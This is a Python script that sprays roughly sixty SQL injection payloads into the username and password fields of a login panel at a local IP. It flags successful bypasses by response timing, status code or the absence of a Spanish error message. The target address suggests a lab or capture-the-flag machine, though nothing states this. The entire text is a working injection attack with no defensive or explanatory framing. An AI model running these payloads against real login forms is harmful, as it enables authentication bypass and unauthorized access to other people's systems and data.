import requests, time, itertools
url="http://172.17.0.2/panel/index.php"
payloads=[
"admin'/**/OR/**/1=1#","admin'/**/OR/**/1=1-- -","admin'/**/OR/**/1=1-- - ",
"admin'||1=1#","admin'||1=1-- -","admin'||'1'=='1","admin'||'1'='1",
"admin'OR'1'='1","admin'OR'1'='1'#","admin'OR'1'='1'-- -","admin'OR(1=1)#","admin'OR(1=1)-- -",
"admin'%09OR%091=1%23","admin'%0aOR%0a1=1%23","admin'/**/OR/**/SLEEP(3)#","admin'OR(SELECT(SLEEP(3)))#","admin'OR(SELECT(SLEEP(3)))-- -",
"admin' oR 1=1#","admin' Or 1=1-- -","admin'||SLEEP(3)#","admin'||SLEEP(3)-- -",
"admin'AND/**/SLEEP(3)#","admin'AND(SELECT(SLEEP(3)))#","admin'AND(SELECT(SLEEP(3)))-- -",
"'/**/OR/**/1=1#","'/**/OR/**/1=1-- -","'||1=1#","'||1=1-- -","'OR'1'='1'#","'OR'1'='1'-- -",
"'OR(1=1)#","'OR(1=1)-- -","'OR(SLEEP(3))#","'OR(SLEEP(3))-- -",
"admin%bf%27%20OR%201=1--%20-","admin' OR '1'='1' /*","admin' OR 1=1 /*","admin' OR 1=1--\n",
"admin' OR 1=1-- -","admin'\tOR\t1=1-- -","admin'\nOR\n1=1-- -","admin'\rOR\r1=1-- -",
"admin' OR 1=1;-- -","admin' OR 1=1;#","admin' OR 1=1 %23",
"admin' UNION SELECT NULL-- -","admin' UNION SELECT NULL,NULL-- -","admin' UNION SELECT NULL,NULL,NULL-- -",
"admin' ORDER BY 1-- -","admin' ORDER BY 2-- -","admin' ORDER BY 3-- -","admin' ORDER BY 4-- -",
"admin' AND 1=1#","admin' AND 1=2#","admin') OR 1=1#","admin\") OR 1=1#",
"admin' or 1=1 limit 1-- -","admin' or 1=1 limit 1#","admin' OR 1=1 LIMIT 1-- -",
]
for p in payloads:
    for field in ("username","password"):
        data={"username":"admin","password":"x"}
        data[field]=p
        t=time.time()
        try:
            r=requests.post(url,data=data,timeout=8)
            dt=time.time()-t
        except Exception as e:
            print("ERR",p,e); continue
        if dt>2 or "Credenciales incorrectas" not in r.text or r.status_code!=200:
            print("HIT",field,dt,r.status_code,len(r.content),repr(p),r.headers.get("Location"))
print("done")
